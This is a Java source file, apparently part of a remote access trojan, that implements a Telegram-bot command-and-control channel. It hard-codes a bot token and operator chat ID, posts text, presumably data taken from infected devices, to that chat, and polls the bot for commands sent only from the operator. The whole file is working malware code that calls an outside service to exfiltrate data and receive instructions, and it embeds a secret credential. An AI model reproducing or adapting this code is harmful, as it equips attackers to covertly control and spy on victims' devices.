package com.example.rat;
import okhttp3.*;
import org.json.JSONArray;
import org.json.JSONObject;
public class TelegramC2 {
    private static final String BOT_TOKEN = "8793490141:AAHZbFp4CNsMvuqqzUk1QRaF3iLx2UlFj90";
    private static final String CHAT_ID = "8614961056";
    private static final String BASE = "https://api.telegram.org/bot" + BOT_TOKEN + "/";
    private static final OkHttpClient client = new OkHttpClient.Builder()
            .connectTimeout(15, java.util.concurrent.TimeUnit.SECONDS)
            .readTimeout(20, java.util.concurrent.TimeUnit.SECONDS).build();
    private static long lastUpdateId = 0;
    public static void send(String text) {
        try {
            if (text == null || text.isEmpty()) return;
            if (text.length() > 4000) text = text.substring(0, 4000) + "\n...[обрезано]";
            RequestBody body = new FormBody.Builder().add("chat_id", CHAT_ID).add("text", text).build();
            Request req = new Request.Builder().url(BASE + "sendMessage").post(body).build();
            client.newCall(req).execute().close();
        } catch (Exception ignored) {}
    }
    public static String poll() {
        try {
            Request req = new Request.Builder().url(BASE + "getUpdates?offset=" + (lastUpdateId + 1) + "&timeout=5").get().build();
            Response resp = client.newCall(req).execute();
            String bodyStr = resp.body() != null ? resp.body().string() : "";
            resp.close();
            JSONObject root = new JSONObject(bodyStr);
            JSONArray updates = root.optJSONArray("result");
            if (updates == null || updates.length() == 0) return null;
            for (int i = 0; i < updates.length(); i++) {
                JSONObject upd = updates.getJSONObject(i);
                lastUpdateId = upd.getLong("update_id");
                JSONObject msg = upd.optJSONObject("message");
                if (msg == null) continue;
                String text = msg.optString("text", "");
                String fromChat = msg.getJSONObject("chat").optString("id", "");
                if (fromChat.equals(CHAT_ID) && !text.isEmpty()) return text;
            }
            return null;
        } catch (Exception e) { return null; }
    }
}
